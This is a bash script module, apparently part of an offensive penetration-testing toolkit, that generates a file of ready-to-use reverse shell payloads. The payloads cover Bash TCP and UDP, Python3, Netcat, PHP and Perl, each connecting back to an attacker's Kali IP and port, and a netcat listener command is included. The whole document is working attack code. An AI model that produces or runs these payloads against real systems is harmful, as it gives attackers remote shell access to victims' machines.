#!/usr/bin/env bash
# phase_payloads.sh - Reverse shell generation
generate_payloads() {
    section "PHASE 3 — REVERSE SHELL PAYLOADS"
    PAYLOAD_FILE="$RESULTS_DIR/payloads.txt"
    info "Attacker: ${BOLD}$KALI_IP:$LPORT${NC}"
    cat > "$PAYLOAD_FILE" << EOF
# ══ REVERSE SHELLS ══════════════════════════════
[Bash TCP] bash -i >& /dev/tcp/$KALI_IP/$LPORT 0>&1
[Bash UDP] bash -i >& /dev/udp/$KALI_IP/$LPORT 0>&1
[Python3] python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("$KALI_IP",$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
[Netcat] nc -e /bin/sh $KALI_IP $LPORT
[PHP] php -r '\$s=fsockopen("$KALI_IP",$LPORT);\$proc=proc_open("/bin/sh",array(0=>\$s,1=>\$s,2=>\$s),\$pipes);'
[Perl] perl -e 'use Socket;\$i="$KALI_IP";\$p=$LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in(\$p,inet_aton(\$i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Listener: nc -lvnp $LPORT
EOF
    cat "$PAYLOAD_FILE"
    success "Saved to $PAYLOAD_FILE"
}